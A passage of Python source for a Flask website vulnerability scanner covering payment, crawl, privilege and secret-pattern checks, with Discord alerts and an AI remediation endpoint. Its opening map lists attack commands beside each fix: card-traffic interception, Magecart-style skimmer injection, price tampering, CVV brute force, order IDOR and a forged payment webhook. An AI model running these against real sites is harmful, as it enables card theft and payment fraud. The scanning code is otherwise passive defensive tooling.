        "tools": [{"name": "Wireshark", "cmd": "wireshark -i eth0 -k  # intercept card numbers in transit"},
                  {"name": "mitmproxy", "cmd": "mitmproxy  # MITM cleartext payment flow"}],
        "fix": "Enforce HTTPS on all payment pages. Redirect HTTP→HTTPS with HSTS."
    },
    "PAY-CARD_IN_PARAMS": {
        "tools": [{"name": "Server logs", "cmd": "grep 'card\\|cvv\\|pan' /var/log/nginx/access.log  # card data in GET logs"}],
        "fix": "Never pass card data in URL parameters. Use POST with HTTPS and tokenisation."
    },
    "PAY-NO_CSP_PAY": {
        "tools": [{"name": "Burp Suite", "cmd": "Inject malicious JS on checkout page → skim card form in real time (Magecart-style)"}],
        "fix": "Strict CSP on payment pages:<pre>Content-Security-Policy: default-src 'self'; script-src 'self' https://js.stripe.com</pre>"
    },
    "PAY-MIXED_CONTENT": {
        "tools": [{"name": "Burp Suite", "cmd": "MITM → replace HTTP-loaded payment script with skimmer"}],
        "fix": "Serve all resources on payment pages over HTTPS. Check for http:// in page source."
    },
    "PAY-INLINE_CARD": {
        "tools": [{"name": "Burp Suite", "cmd": "Burp Repeater → replay checkout POST with modified amount=0.01"}],
        "fix": "Use a PCI-DSS compliant payment processor (Stripe, Braintree). Never handle raw card data server-side."
    },
    "PAY-NO_SUBRESOURCE_INTEGRITY": {
        "tools": [{"name": "CDN compromise", "cmd": "If CDN is compromised, payment page loads malicious script without SRI blocking it (Magecart)"}],
        "fix": "Add integrity hashes to all external scripts on payment pages:<pre>&lt;script src=\"https://cdn.example.com/pay.js\"\n  integrity=\"sha384-HASH\"\n  crossorigin=\"anonymous\"&gt;&lt;/script&gt;</pre>"
    },
    "PAY-AMOUNT_TAMPER": {
        "tools": [{"name": "Burp Suite", "cmd": "Burp Intercept → modify amount=100.00 to amount=0.01 in POST body → see if server accepts"}],
        "fix": "Always compute order total server-side from stored product prices. Never trust client-submitted price:<pre># Python example\norder_total = sum(product_price(id) * qty for id,qty in cart.items())\n# NOT: total = request.form['total']</pre>"
    },
    "PAY-IDOR_ORDER": {
        "tools": [{"name": "Burp Suite", "cmd": "GET /api/orders/1234 → change to /api/orders/1235 → access other user orders"},
                  {"name": "ffuf", "cmd": "ffuf -u https://target.com/orders/FUZZ -w ids.txt -mc 200"}],
        "fix": "Authorise every order access against the authenticated user:<pre># Check ownership before returning order\nif order.user_id != current_user.id:\n    abort(403)</pre>"
    },
    "PAY-NO_RATE_LIMIT": {
        "tools": [{"name": "Burp Intruder", "cmd": "Burp Intruder → enumerate card numbers or CVV bruteforce at /checkout"},
                  {"name": "ffuf", "cmd": "ffuf -u https://target.com/checkout -X POST -d 'cvv=FUZZ' -w cvv.txt"}],
        "fix": "Rate limit payment endpoints and lock after N failures:<pre># Flask-Limiter example\n@limiter.limit('5 per minute')\ndef checkout(): ...</pre>"
    },
    "PAY-INSECURE_WEBHOOK": {
        "tools": [{"name": "curl", "cmd": "curl -X POST https://target.com/webhook/payment -d '{\"status\":\"paid\",\"amount\":0.01}'  # fake payment confirmation"}],
        "fix": "Validate webhook signatures before trusting payload:<pre># Stripe example\nstripe.Webhook.construct_event(payload, sig_header, endpoint_secret)</pre>"
    },
}


def enrich(findings: list, module_name: str) -> list:
    """Add tools, fix, module fields to every finding."""
    for f in findings:
        f["module"] = module_name
        fid = f.get("id", "")
        # exact match first
        meta = EXPLOIT_MAP.get(fid)
        # prefix match fallback
        if not meta:
            for key, val in EXPLOIT_MAP.items():
                if fid.startswith(key):
                    meta = val
                    break
        if meta:
            f.setdefault("tools", meta.get("tools", []))
            f.setdefault("fix", meta.get("fix", ""))
    return findings


# ─────────────────────────────────────────────────────────────────────────────
# PAYMENT SECURITY MODULE
# ─────────────────────────────────────────────────────────────────────────────

def check_payment(url: str) -> list:
    """Passive payment checks only; never probe guessed order or webhook endpoints."""
    findings = []
    try:
        r = requests.get(url, timeout=TIMEOUT, headers={'User-Agent': UA}, allow_redirects=True, verify=False)
        soup = BeautifulSoup(r.text, 'html.parser')
        forms = []
        for form in soup.find_all('form'):
            fields = ' '.join((x.get('name','')+' '+x.get('id','')+' '+x.get('placeholder','')).lower() for x in form.find_all('input'))
            if any(k in fields for k in ('card','credit','debit','cvv','cvc','expiry','expiration','pan')): forms.append(form)
        if not forms: return findings
        for i, form in enumerate(forms):
            if form.get('method','get').lower() == 'get':
                findings.append({'id':'PAY-CARD_IN_PARAMS-'+str(i),'name':'Card Data Submitted via GET','severity':'CRITICAL','status':'VULNERABLE',
                    'detail':'A form containing card fields uses GET, which can expose submitted values in URLs and logs.','evidence':'Form action='+form.get('action','')})
        if r.url.startswith('http://'):
            findings.append({'id':'PAY-NO_HTTPS','name':'Payment Form Not Served Over HTTPS','severity':'CRITICAL','status':'VULNERABLE',
                'detail':'A page containing payment-card fields was served over HTTP.','evidence':r.url})
        if not r.headers.get('content-security-policy'):
            findings.append({'id':'PAY-NO_CSP_PAY','name':'Payment Page Missing CSP','severity':'MEDIUM','status':'INFO',
                'detail':'Payment form page has no CSP response header; review as a hardening opportunity.','evidence':'Content-Security-Policy: absent'})
    except Exception as e:
        findings.append({'id':'PAY-ERROR','name':'Payment Check Error','severity':'INFO','status':'ERROR','detail':str(e),'evidence':''})
    return findings



# ─────────────────────────────────────────────────────────────────────────────
# DEEP SITE DISCOVERY — bounded, same-origin, read-only crawl
# ─────────────────────────────────────────────────────────────────────────────

def deep_site_discovery(start_url: str) -> list:
    """Map a bounded portion of the site and passively inspect same-origin pages/assets."""
    findings = []
    parsed_start = urllib.parse.urlparse(start_url)
    origin_host = (parsed_start.hostname or "").lower()
    origin_port = parsed_start.port
    origin_scheme = parsed_start.scheme.lower()
    if origin_scheme not in ("http", "https") or not origin_host:
        return findings

    def same_origin(candidate):
        p = urllib.parse.urlparse(candidate)
        return (p.scheme.lower() in ("http", "https")
                and (p.hostname or "").lower() == origin_host
                and p.port == origin_port)

    def safe_page_url(candidate):
        p = urllib.parse.urlparse(candidate)
        if not same_origin(candidate) or p.username or p.password:
            return None
        if p.path.lower().endswith((".pdf", ".zip", ".gz", ".png", ".jpg", ".jpeg", ".gif",
                                    ".webp", ".svg", ".ico", ".woff", ".woff2", ".ttf", ".mp4", ".mp3")):
            return None
        if re.search(r"/(logout|log-out|signout|sign-out|delete|remove|unsubscribe)(?:/|$)", p.path, re.I):
            return None
        return urllib.parse.urlunparse((p.scheme, p.netloc, p.path or "/", "", "", ""))

    start = safe_page_url(start_url)
    if not start:
        return findings

    queue_pages = [(start, 0)]
    seen = set()
    page_rows = []
    forms_total = 0
    scripts = set()
    external_hosts = set()
    findings_seen = set()

    while queue_pages and len(seen) < 30:
        page_url, depth = queue_pages.pop(0)
        if page_url in seen:
            continue
        seen.add(page_url)
        try:
            response = requests.get(page_url, timeout=7, headers={"User-Agent": UA},
                                    allow_redirects=True, verify=False, stream=True)
            final_url = response.url
            if not same_origin(final_url):
                response.close()
                continue
            content_type = response.headers.get("content-type", "").lower()
            if "text/html" not in content_type and "application/xhtml+xml" not in content_type:
                response.close()
                continue
            chunks = []
            total = 0
            for chunk in response.iter_content(16384):
                if not chunk:
                    continue
                total += len(chunk)
                if total > 500000:
                    break
                chunks.append(chunk)
            body = b"".join(chunks).decode(response.encoding or "utf-8", errors="replace")
            headers = {k.lower(): v for k, v in response.headers.items()}
            status_code = response.status_code
            response.close()
            page_rows.append((page_url, status_code, content_type, headers))
            soup = BeautifulSoup(body, "html.parser")

            # Per-page security header coverage. Missing headers are observations, not proof of exploitability.
            for header, label in (("content-security-policy", "CSP"),
                                  ("x-content-type-options", "X-Content-Type-Options"),
                                  ("referrer-policy", "Referrer-Policy")):
                if not headers.get(header):
                    key = ("PAGE-HDR-" + header, page_url)
                    if key not in findings_seen:
                        findings_seen.add(key)
                        findings.append({"id": "DEEP-" + header.upper().replace("-", "_"),
                            "name": f"Page missing {label}", "severity": "INFO", "status": "INFO",
                            "detail": "This page response did not include the observed security header. Review based on application requirements.",
                            "evidence": page_url})

            page_forms = soup.find_all("form")
            forms_total += len(page_forms)
            for idx, form in enumerate(page_forms[:15]):
                method = (form.get("method") or "get").upper()
                inputs = form.find_all("input")
                has_password = any((x.get("type") or "").lower() == "password" for x in inputs)
                names = " ".join((x.get("name") or "").lower() for x in inputs)
                csrf_hint = any(token in names for token in ("csrf", "_token", "authenticity_token"))
                if method == "GET" and has_password:
                    findings.append({"id": f"DEEP-PASSWORD-GET-{len(findings)}",
                        "name": "Password field in GET form", "severity": "CRITICAL", "status": "VULNERABLE",
                        "detail": "A discovered form appears to submit a password using GET, which can place credentials in URLs and logs.",
                        "evidence": page_url + " · form action=" + str(form.get("action", ""))[:180]})
                elif method == "POST" and not csrf_hint:
                    findings.append({"id": f"DEEP-CSRF-REVIEW-{len(findings)}",
                        "name": "POST form needs CSRF review", "severity": "INFO", "status": "INFO",
                        "detail": "No conventional CSRF token field was visible. Protection may be implemented elsewhere; verify manually.",
                        "evidence": page_url + " · form action=" + str(form.get("action", ""))[:180]})

            for tag, attr in (("a", "href"), ("area", "href")):
                for node in soup.find_all(tag):
                    raw = node.get(attr)
                    if not raw:
                        continue
                    absolute = urllib.parse.urljoin(page_url, raw)
                    candidate = safe_page_url(absolute)
                    if candidate and candidate not in seen and depth < 2 and len(seen) + len(queue_pages) < 30:
                        queue_pages.append((candidate, depth + 1))
                    elif urllib.parse.urlparse(absolute).hostname and not same_origin(absolute):
                        external_hosts.add(urllib.parse.urlparse(absolute).hostname.lower())

            for script in soup.find_all("script", src=True):
                asset = urllib.parse.urljoin(page_url, script.get("src", ""))
                if same_origin(asset) and len(scripts) < 30:
                    scripts.add(asset)
                elif urllib.parse.urlparse(asset).hostname and not same_origin(asset):
                    external_hosts.add(urllib.parse.urlparse(asset).hostname.lower())

            for link in soup.find_all("link", href=True):
                asset = urllib.parse.urljoin(page_url, link.get("href", ""))
                if same_origin(asset) and (asset.lower().split("?")[0].endswith((".js", ".css"))) and len(scripts) < 30:
                    scripts.add(asset)
                elif urllib.parse.urlparse(asset).hostname and not same_origin(asset):
                    external_hosts.add(urllib.parse.urlparse(asset).hostname.lower())

        except requests.RequestException:
            continue
        except Exception:
            continue
        time.sleep(0.15)

    # Inspect a bounded number of same-origin JavaScript/CSS assets without executing them.
    asset_count = 0
    for asset_url in list(scripts)[:30]:
        try:
            response = requests.get(asset_url, timeout=6, headers={"User-Agent": UA},
                                    allow_redirects=True, verify=False, stream=True)
            if not same_origin(response.url):
                response.close()
                continue
            ctype = response.headers.get("content-type", "").lower()
            if not any(x in ctype for x in ("javascript", "ecmascript", "text/css")) and not asset_url.lower().split("?")[0].endswith((".js", ".css")):
                response.close()
                continue
            chunks, size = [], 0
            for chunk in response.iter_content(16384):
                if not chunk:
                    continue
                size += len(chunk)
                if size > 300000:
                    break
                chunks.append(chunk)
            source = b"".join(chunks).decode("utf-8", errors="replace")
            response.close()
            asset_count += 1
            if re.search(r"sourceMappingURL\s*=", source):
                findings.append({"id": f"DEEP-SOURCEMAP-{asset_count}",
                    "name": "JavaScript/CSS source map reference discovered", "severity": "INFO", "status": "INFO",
                    "detail": "A public asset references a source map. Review whether source maps disclose source code or internal paths.",
                    "evidence": asset_url})
            # Report only a redacted pattern indicator; never return token/secret values.
            secret_patterns = [
                (r"(?i)\bAKIA[0-9A-Z]{16}\b", "AWS access-key-like string"),
                (r"(?i)\bAIza[0-9A-Za-z_-]{30,}\b", "Google API-key-like string"),
                (r"(?i)\bgh[pousr]_[A-Za-z0-9]{30,}\b", "GitHub token-like string"),
                (r"(?i)\bsk_live_[0-9A-Za-z]{16,}\b", "Live payment secret-key-like string"),
            ]
            for pattern, label in secret_patterns:
                if re.search(pattern, source):
                    findings.append({"id": "DEEP-POSSIBLE-SECRET-" + str(asset_count) + "-" + str(len(findings)),
                        "name": "Possible hard-coded secret pattern in public asset", "severity": "HIGH", "status": "INFO",
                        "detail": f"Found a {label} pattern in a publicly served asset. This is unverified; rotate only if confirmed to be a real secret.",
                        "evidence": asset_url + " · value deliberately redacted"})
        except Exception:
            continue

    inventory = [
        f"HTML pages visited: {len(page_rows)} (crawl limit 30; depth limit 2)",
        f"Same-origin JS/CSS assets inspected: {asset_count}",
        f"Forms discovered: {forms_total}",
        f"External hostnames referenced: {len(external_hosts)}",
    ]
    if page_rows:
        inventory.append("Discovered pages: " + ", ".join(row[0] for row in page_rows[:18]))
    if external_hosts:
        inventory.append("External hosts: " + ", ".join(sorted(external_hosts)[:15]))
    findings.insert(0, {"id": "DEEP-SITE-INVENTORY", "name": "Website discovery inventory",
        "severity": "INFO", "status": "INFO",
        "detail": "Read-only crawl completed with bounded page and asset limits. This is an inventory, not proof of security.",
        "evidence": "\n".join(inventory)})
    return findings




# ─────────────────────────────────────────────────────────────────────────────
# PRIVILEGE / "GOD MODE" CHECK — passive client-side source review only
# ─────────────────────────────────────────────────────────────────────────────

def check_privilege_controls(url: str) -> list:
    """Inspect public HTML/JS for admin hints; never execute or attempt a bypass."""
    findings = []
    parsed = urllib.parse.urlparse(url)
    origin = (parsed.scheme.lower(), (parsed.hostname or "").lower(), parsed.port)
    if parsed.scheme not in ("http", "https") or not parsed.hostname:
        return findings

    def same_origin(candidate):
        p = urllib.parse.urlparse(candidate)
        return (p.scheme.lower(), (p.hostname or "").lower(), p.port) == origin

    sources, asset_urls = [], []
    try:
        page = requests.get(url, timeout=TIMEOUT, headers={"User-Agent": UA},
                            allow_redirects=False, verify=False)
        if page.status_code not in (200, 206):
            return [{"id":"PRIV-SOURCE-UNAVAILABLE","name":"Privilege checker could not inspect page source",
                     "severity":"INFO","status":"INFO",
                     "detail":"The page did not return a directly inspectable success response. Admin authorization was not tested.",
                     "evidence":"HTTP " + str(page.status_code)}]
        if not any(x in page.headers.get("content-type", "").lower()
                   for x in ("text/html", "application/xhtml+xml")):
            return [{"id":"PRIV-NONHTML","name":"Privilege checker received non-HTML content",
                     "severity":"INFO","status":"INFO",
                     "detail":"No browser application source was inspected; server-side admin authorization remains unverified.",
                     "evidence":page.headers.get("content-type", "content type unavailable")[:120]}]
        soup = BeautifulSoup(page.text[:500000], "html.parser")
        for script in soup.find_all("script"):
            inline = script.string or script.get_text() or ""
            if inline.strip():
                sources.append((page.url + " · inline script", inline[:300000]))
            raw_src = script.get("src")
            if raw_src:
                asset = urllib.parse.urljoin(page.url, raw_src)
                if same_origin(asset) and asset not in asset_urls and len(asset_urls) < 15:
                    asset_urls.append(asset)
    except requests.RequestException:
        return [{"id":"PRIV-SOURCE-ERROR","name":"Privilege checker source request failed",
                 "severity":"INFO","status":"ERROR",
                 "detail":"Could not retrieve the page source; no privilege conclusion can be made.",
                 "evidence":"Request failed"}]

    for asset in asset_urls:
        try:
            response = requests.get(asset, timeout=6, headers={"User-Agent": UA},
                                    allow_redirects=False, verify=False, stream=True)
            if response.status_code != 200 or not same_origin(response.url):
                response.close()
                continue
            chunks, size = [], 0
            for chunk in response.iter_content(16384):
                if not chunk:
                    continue
                size += len(chunk)
                if size > 300000:
                    break
                chunks.append(chunk)
            response.close()
            sources.append((asset, b"".join(chunks).decode("utf-8", errors="replace")))
        except Exception:
            continue

    source_patterns = [
        (re.compile(r"""(?:localStorage|sessionStorage)\s*(?:\.\s*getItem\s*\(\s*["'][^"']*(?:admin|role|privilege)[^"']*["']|\[\s*["'][^"']*(?:admin|role|privilege)[^"']*["']\s*\])""", re.I),
         "Browser storage appears to be used for an admin/role/privilege value"),
        (re.compile(r"""\b(?:isAdmin|is_admin|adminMode|godMode|isSuperuser)\s*[:=]\s*(?:true|["']admin["'])""", re.I),
         "A client-side admin-mode flag or admin role literal was found"),
        (re.compile(r"""\b(?:user|currentUser|account)\s*\.\s*(?:role|isAdmin|is_admin|permissions?)\b""", re.I),
         "Client code reads a user role/admin/permission property"),
        (re.compile(r"""\b(?:role|roles)\b.{0,80}["']admin["']""", re.I | re.S),
         "Client code contains an admin role comparison or reference"),
    ]
    route_pattern = re.compile(r"""(?:/api/(?:v\d+/)?(?:admin|manage|users|roles|permissions)(?:[/?"'#]|\b)|/admin(?:/|\?|["'#]|\b))""", re.I)

    matches, routes = [], []
    for source_name, source in sources:
        for pattern, label in source_patterns:
            if pattern.search(source):
                matches.append((label, source_name))
                break
        if route_pattern.search(source):
            routes.append(source_name)

    for index, (label, source_name) in enumerate(matches[:8], 1):
        findings.append({"id":"PRIV-CLIENT-ADMIN-" + str(index),
            "name":"Client-side admin/privilege control indicator",
            "severity":"INFO","status":"INFO",
            "detail":label + ". This is not proof of a vulnerability: client-side flags may only control the UI. The server must independently authenticate the user and authorize every privileged API request.",
            "evidence":source_name[:240]})

    if routes:
        findings.append({"id":"PRIV-ADMIN-ROUTE-REFERENCES",
            "name":"Admin-related route referenced in public client source",
            "severity":"INFO","status":"INFO",
            "detail":"Public source references an admin-related route. A route name or hidden admin page is not itself a vulnerability; verify that unauthenticated users receive no sensitive data and that every action enforces server-side role and object-level authorization.",
            "evidence":"\n".join(routes[:8])[:1200]})

    if not matches and not routes:
        findings.append({"id":"PRIV-NO-CLIENT-SIGNAL",
            "name":"No obvious client-side admin flag detected",
            "severity":"INFO","status":"INFO",
            "detail":"No common admin/role flag or admin-route pattern was identified in the inspected public source. This does not prove that privilege escalation is impossible; server-side authorization was not verified.",
            "evidence":"Inspected page HTML and up to 15 same-origin JavaScript files; scripts were not executed."})

    findings.append({"id":"PRIV-SERVER-AUTH-NOT-VERIFIED",
        "name":"Server-side privilege enforcement requires verification",
        "severity":"INFO","status":"INFO",
        "detail":"A browser-console edit must never grant real privileges. Enforce roles and permissions on the server for every admin API request, deny by default, validate object ownership, and never trust role values sent by the browser. NOVA did not attempt an admin action or bypass authentication.",
        "evidence":"Passive source inspection only; authenticated authorization testing was not performed."})
    return findings


def send_discord_completion(webhook_url: str, result: dict) -> bool:
    """Send a compact completion notice only to Discord webhook endpoints."""
    if not webhook_url:
        return False
    try:
        parsed = urllib.parse.urlparse(webhook_url)
        host = (parsed.hostname or "").lower()
        if (parsed.scheme != "https" or host not in ("discord.com", "discordapp.com")
                or not parsed.path.startswith("/api/webhooks/") or parsed.username or parsed.password):
            return False
        summary = result.get("summary", {})
        findings = result.get("findings", [])
        top = [f"• **{f.get('severity','INFO')}** {str(f.get('name','Finding'))[:140]}"
               for f in findings if f.get("status") == "VULNERABLE"][:10]
        inventory = next((f for f in findings if f.get("id") == "DEEP-SITE-INVENTORY"), None)
        pages_line = ""
        if inventory:
            first = (inventory.get("evidence") or "").splitlines()
            pages_line = next((x for x in first if x.startswith("HTML pages visited:")), "")
        lines = [
            f"**Target:** {str(result.get('target',''))[:180]}",
            f"**Security score:** {result.get('score', 0)}/100",
            f"**Findings:** {summary.get('CRITICAL',0)} critical · {summary.get('HIGH',0)} high · {summary.get('MEDIUM',0)} medium · {summary.get('LOW',0)} low",
        ]
        if pages_line:
            lines.append("**Discovery:** " + pages_line)
        lines.extend(top or ["No confirmed vulnerable-status findings were reported."])
        payload = {"content": "🔎 **NOVA scan completed**\n" + "\n".join(lines)}
        response = requests.post(webhook_url, json=payload, timeout=8, allow_redirects=False)
        return response.status_code in (200, 204)
    except Exception:
        return False

def run_scan(url: str, q: queue.Queue, deep: bool = True, discord_webhook: str = ""):
    parsed = urllib.parse.urlparse(url)
    if not parsed.scheme:
        url = "https://" + url
        parsed = urllib.parse.urlparse(url)
    host = parsed.hostname or parsed.netloc

    checks = [
        ("Security Headers",    lambda: check_headers(url)),
        ("SSL/TLS",             lambda: check_ssl(host)),
        ("DNS Security",        lambda: check_dns(host)),
        ("Sensitive Paths",     lambda: check_common_paths(url.rstrip("/"))),
        ("Redirects",           lambda: check_redirects(url)),
        ("Cookie Security",     lambda: check_cookies(url)),
        ("Form Security",       lambda: check_forms(url)),
        ("CORS Policy",         lambda: check_cors(url)),
        ("Open Ports",          lambda: check_port_common(host)),
        ("Payment Security",    lambda: check_payment(url)),
        ("Privilege & Admin Controls", lambda: check_privilege_controls(url)),
    ]
    if deep:
        checks.append(("Deep Website Discovery", lambda: deep_site_discovery(url)))

    all_findings = []
    for name, fn in checks:
        q.put({"type": "progress", "module": name, "status": "running"})
        try:
            results = enrich(fn(), name)
            all_findings.extend(results)
            q.put({"type": "progress", "module": name, "status": "done",
                   "count": len([r for r in results if r["status"] == "VULNERABLE"])})
        except Exception as e:
            q.put({"type": "progress", "module": name, "status": "error", "error": str(e)})

    sev_order = {"CRITICAL": 0, "HIGH": 1, "MEDIUM": 2, "LOW": 3, "INFO": 4}
    all_findings.sort(key=lambda x: sev_order.get(x["severity"], 5))
    counts = {s: len([f for f in all_findings if f["severity"] == s and f["status"] == "VULNERABLE"])
              for s in ["CRITICAL", "HIGH", "MEDIUM", "LOW"]}
    score = max(0, 100 - counts["CRITICAL"]*20 - counts["HIGH"]*10 - counts["MEDIUM"]*5 - counts["LOW"]*2)
    result = {"findings": all_findings, "summary": counts, "score": score, "target": url}
    if discord_webhook:
        sent = send_discord_completion(discord_webhook, result)
        result["discord_notified"] = sent
    q.put({"type": "done", **result})


# ─────────────────────────────────────────────────────────────────────────────
# API ENDPOINTS
# ─────────────────────────────────────────────────────────────────────────────

@app.route("/")
def index():
    return send_from_directory(BASE_DIR, "index.html")

@app.route("/api/scan", methods=["POST"])
def api_scan():
    data = request.get_json(silent=True) or {}
    url = data.get("url", "")
    if not isinstance(url, str) or not url.strip():
        return jsonify({"error": "No URL provided"}), 400
    url = url.strip()
    if len(url) > 2048:
        return jsonify({"error": "URL is too long"}), 400
    if not urllib.parse.urlparse(url).scheme:
        url = "https://" + url
    parsed = urllib.parse.urlparse(url)
    if parsed.scheme not in ("http", "https") or not parsed.hostname or parsed.username or parsed.password:
        return jsonify({"error": "Enter a valid HTTP or HTTPS website URL"}), 400
    deep = data.get("deep_scan", True) is True
    webhook = data.get("discord_webhook", "")
    if webhook is None:
        webhook = ""
    if not isinstance(webhook, str) or len(webhook) > 500:
        return jsonify({"error": "Invalid Discord webhook value"}), 400
    if webhook:
        wp = urllib.parse.urlparse(webhook)
        if (wp.scheme != "https" or (wp.hostname or "").lower() not in ("discord.com", "discordapp.com")
                or not wp.path.startswith("/api/webhooks/") or wp.username or wp.password):
            return jsonify({"error": "Webhook must be a Discord webhook URL"}), 400

    q = queue.Queue()

    def stream():
        t = threading.Thread(target=run_scan, args=(url, q, deep, webhook), daemon=True)
        t.start()
        while True:
            try:
                msg = q.get(timeout=60)
                yield f"data: {json.dumps(msg)}\n\n"
                if msg.get("type") == "done":
                    break
            except queue.Empty:
                yield f"data: {json.dumps({'type':'error','message':'Scan timeout'})}\n\n"
                break

    return Response(stream(), mimetype="text/event-stream",
                    headers={"Cache-Control": "no-cache", "X-Accel-Buffering": "no"})


@app.route("/api/ai/remediation", methods=["POST"])
def api_ai_remediation():
    """Generate evidence-grounded remediation, falling back to the other configured provider."""
    data = request.get_json(silent=True) or {}
    finding = {}
    for key in ("id", "name", "severity", "module", "detail", "evidence"):
        value = data.get(key, "")
        if not isinstance(value, str):
            return jsonify({"error": "Invalid finding data"}), 400
        finding[key] = value[:2000]
    if not finding["name"] or not finding["detail"]:
        return jsonify({"error": "Finding name and detail are required"}), 400

    primary = os.environ.get("AI_PROVIDER", "gemini").strip().lower()
    if primary not in ("gemini", "openai"):
        return jsonify({"error": "AI_PROVIDER must be 'gemini' or 'openai'."}), 400
    providers = [primary, "openai" if primary == "gemini" else "gemini"]
    try:
        timeout = min(max(int(os.environ.get("AI_TIMEOUT", "25")), 5), 60)
    except ValueError:
        timeout = 25

    prompt = (
        "You are a defensive application security engineer. Use only supplied evidence; "
        "do not claim an exploit was confirmed unless evidence says so. Give practical remediation "
        "steps, safe configuration examples where useful, verification steps, and cautions. "
        "Keep the answer concise.\n\n"
        f"Finding ID: {finding['id']}\nName: {finding['name']}\nSeverity: {finding['severity']}\n"
        f"Module: {finding['module']}\nDetail: {finding['detail']}\nEvidence: {finding['evidence']}"
    )
    errors = []
    for provider in providers:
        try:
            if provider == "gemini":
                api_key = os.environ.get("GEMINI_API_KEY", "").strip()
                if not api_key:
                    errors.append("Gemini key is not configured")
                    continue
                model = os.environ.get("GEMINI_MODEL", "gemini-3.5-flash")
                response = requests.post(
                    f"https://generativelanguage.googleapis.com/v1beta/models/{model}:generateContent",
                    headers={"x-goog-api-key": api_key, "Content-Type": "application/json"},
                    json={"contents": [{"parts": [{"text": prompt}]}],
                          "generationConfig": {"temperature": 0.2, "maxOutputTokens": 1200}},
                    timeout=timeout)
                response.raise_for_status()
                payload = response.json()
                candidates = payload.get("candidates") or []
                if not candidates:
                    feedback = payload.get("promptFeedback") or {}
                    reason = feedback.get("blockReason") or payload.get("error", {}).get("message")
                    raise ValueError("Gemini supplied no candidate" + (": " + str(reason)[:240] if reason else ""))
                parts = (candidates[0].get("content") or {}).get("parts") or []
                result = "\\n".join(part.get("text", "") for part in parts if isinstance(part, dict) and part.get("text"))
            else:
                api_key = os.environ.get("OPENAI_API_KEY", "").strip()
                if not api_key:
                    errors.append("OpenAI key is not configured")
                    continue
                model = os.environ.get("OPENAI_MODEL", "gpt-4o-mini")
                response = requests.post(
                    "https://api.openai.com/v1/chat/completions",
                    headers={"Authorization": f"Bearer {api_key}", "Content-Type": "application/json"},
                    json={"model": model, "messages": [
                        {"role": "system", "content": "Provide careful, evidence-based defensive security remediation."},
                        {"role": "user", "content": prompt}], "temperature": 0.2},
                    timeout=timeout)
                response.raise_for_status()
                payload = response.json()
                choices = payload.get("choices") or []
                if not choices:
                    message = (payload.get("error") or {}).get("message")
                    raise ValueError("OpenAI supplied no choices" + (": " + str(message)[:240] if message else ""))
                message = choices[0].get("message") or {}
                content = message.get("content")
                if isinstance(content, list):
                    result = "\\n".join(
                        item.get("text", "") for item in content
                        if isinstance(item, dict) and item.get("type") in ("text", "output_text")
                    )
                else:
                    result = content or ""

            if isinstance(result, str) and result.strip():
                return jsonify({"provider": provider, "remediation": result.strip()})
            errors.append(f"{provider} returned an empty response")
        except requests.Timeout:
            errors.append(f"{provider} timed out")
        except requests.HTTPError as exc:
            status = exc.response.status_code if exc.response is not None else 502
            errors.append(f"{provider} returned HTTP {status}")
        except (KeyError, IndexError, TypeError, ValueError) as exc:
            # Keep diagnostics useful without ever returning request headers or API keys.
            errors.append(f"{provider} response could not be parsed: {str(exc)[:260]}")
        except requests.RequestException:
            errors.append(f"Could not connect to {provider}")

    return jsonify({"error": "AI providers unavailable: " + "; ".join(errors)}), 503

@app.route("/health")
def health():
    return jsonify({"status": "ok", "time": datetime.now().isoformat()})

if __name__ == "__main__":
    import urllib3
    urllib3.disable_warnings()
    port = int(os.environ.get('PORT', 5000))
    print(f"VulnScanner running on port {port}")
    print("Install deps: pip install flask flask-cors requests dnspython beautifulsoup4 cryptography")
    app.run(host="0.0.0.0", port=5000, debug=False, threaded=True)
